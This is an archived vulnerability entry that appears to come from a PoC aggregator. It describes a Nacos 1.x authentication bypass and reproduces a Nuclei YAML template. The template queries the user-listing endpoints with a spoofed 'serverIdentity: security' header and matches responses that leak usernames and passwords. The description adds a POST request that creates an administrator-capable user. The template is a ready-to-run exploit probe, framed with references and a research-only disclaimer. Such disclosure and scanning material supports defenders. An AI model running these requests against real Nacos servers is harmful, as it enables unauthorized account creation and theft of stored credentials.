---
title: 'nacos-auth-bypass: Nacos 1.x - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Nacos
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nacos-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/_kUAVmTYOaQs7YhN1mk-GryyU2vQ6leb5mB75S5kY9_9ginzHRsapzEjbAQdfq-inYyDi2NpIEHVvTgOSOG1rNU3UiRG
references:
- https://www.tenable.com/plugins/nessus/154416
- https://www.sentinelone.com/vulnerability-database/cve-2021-29442/
- https://s4e.io/tools/nacos-unauthenticated-access-scanner
- https://nacos.io/en-us/docs/auth.html
- https://github.com/alibaba/nacos/issues/4701
- https://www.vicarius.io/vsociety/posts/novel-exploit-for-authentication-bypass-in-nacos-alibaba-cve-2021-29442
- https://pentest-tools.com/vulnerabilities-exploits/nacos-141-authentication-bypass_23027
- https://medium.com/@Parag_Bagul/how-i-was-able-to-bypass-philips-authentication-c3bd3e1df9ff
- https://www.cnblogs.com/Hi-blog/p/nacos-authentication-bypass.html
- https://securitylab.github.com/advisories/GHSL-2020-325_326-nacos/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nacos-auth-bypass.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2021-29441
- https://github.com/alibaba/nacos/issues/4593
- https://www.acunetix.com/vulnerabilities/web/alibaba-nacos-authentication-bypass-cve-2021-29441/
---

# nacos-auth-bypass: Nacos 1.x - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_kUAVmTYOaQs7YhN1mk-GryyU2vQ6leb5mB75S5kY9_9ginzHRsapzEjbAQdfq-inYyDi2NpIEHVvTgOSOG1rNU3UiRG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nacos
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nacos 1.x was discovered. A default Nacos instance needs to modify the application.properties configuration file or add the JVM startup variable Dnacos.core.auth.enabled=true to enable the authentication function (reference: https://nacos.io/en-us/docs/auth.html). But authentication can still be bypassed under certain circumstances and any interface can be called as in the following example that can add a new user (POST https://127.0.0.1:8848/nacos/v1/auth/users?username=test&password=test). That user can then log in to the console to access, modify, and add data.

## PoC

```yaml
id: nacos-auth-bypass

info:
  name: Nacos 1.x - Authentication Bypass
  author: taielab,pikpikcu,SleepingBag945
  severity: critical
  description: |
    Nacos 1.x was discovered. A default Nacos instance needs to modify the application.properties configuration file or add the JVM startup variable Dnacos.core.auth.enabled=true to enable the authentication function (reference: https://nacos.io/en-us/docs/auth.html). But authentication can still be bypassed under certain circumstances and any interface can be called as in the following example that can add a new user (POST https://127.0.0.1:8848/nacos/v1/auth/users?username=test&password=test). That user can then log in to the console to access, modify, and add data.
  reference:
    - https://github.com/alibaba/nacos/issues/4593
    - https://nacos.io/en-us/docs/auth.html
    - https://zhuanlan.zhihu.com/p/602021283
  classification:
    cpe: cpe:2.3:a:alibaba:nacos:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: alibaba
    product: nacos
    fofa-query: app="NACOS"
  tags: nacos,auth-bypass,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/nacos/v1/auth/users?pageNo=1&pageSize=9"
      - "{{BaseURL}}/v1/auth/users?pageNo=1&pageSize=9"

    headers:
      serverIdentity: security
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"totalCount":'
          - '"username":'
          - '"password":'
          - '"pagesAvailable":'
        condition: and

      - type: word
        part: header
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f5347a9a9c1c0e755fea8bbe7f36c5cfadde3b78314e3cf9c9c16dc631157545022100bdde6548528729a5ab46b97f2eeab50c57ed98710cc57b8478624a8fc5702b0f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nacos-auth-bypass-nacos-1-x-authentication-bypass.yaml`](../../pocs/2025/2025_nacos-auth-bypass-nacos-1-x-authentication-bypass.yaml)


## 参考链接

- https://www.tenable.com/plugins/nessus/154416
- https://www.sentinelone.com/vulnerability-database/cve-2021-29442/
- https://s4e.io/tools/nacos-unauthenticated-access-scanner
- https://nacos.io/en-us/docs/auth.html
- https://github.com/alibaba/nacos/issues/4701
- https://www.vicarius.io/vsociety/posts/novel-exploit-for-authentication-bypass-in-nacos-alibaba-cve-2021-29442
- https://pentest-tools.com/vulnerabilities-exploits/nacos-141-authentication-bypass_23027
- https://medium.com/@Parag_Bagul/how-i-was-able-to-bypass-philips-authentication-c3bd3e1df9ff
- https://www.cnblogs.com/Hi-blog/p/nacos-authentication-bypass.html
- https://securitylab.github.com/advisories/GHSL-2020-325_326-nacos/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nacos-auth-bypass.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2021-29441
- https://github.com/alibaba/nacos/issues/4593
- https://www.acunetix.com/vulnerabilities/web/alibaba-nacos-authentication-bypass-cve-2021-29441/
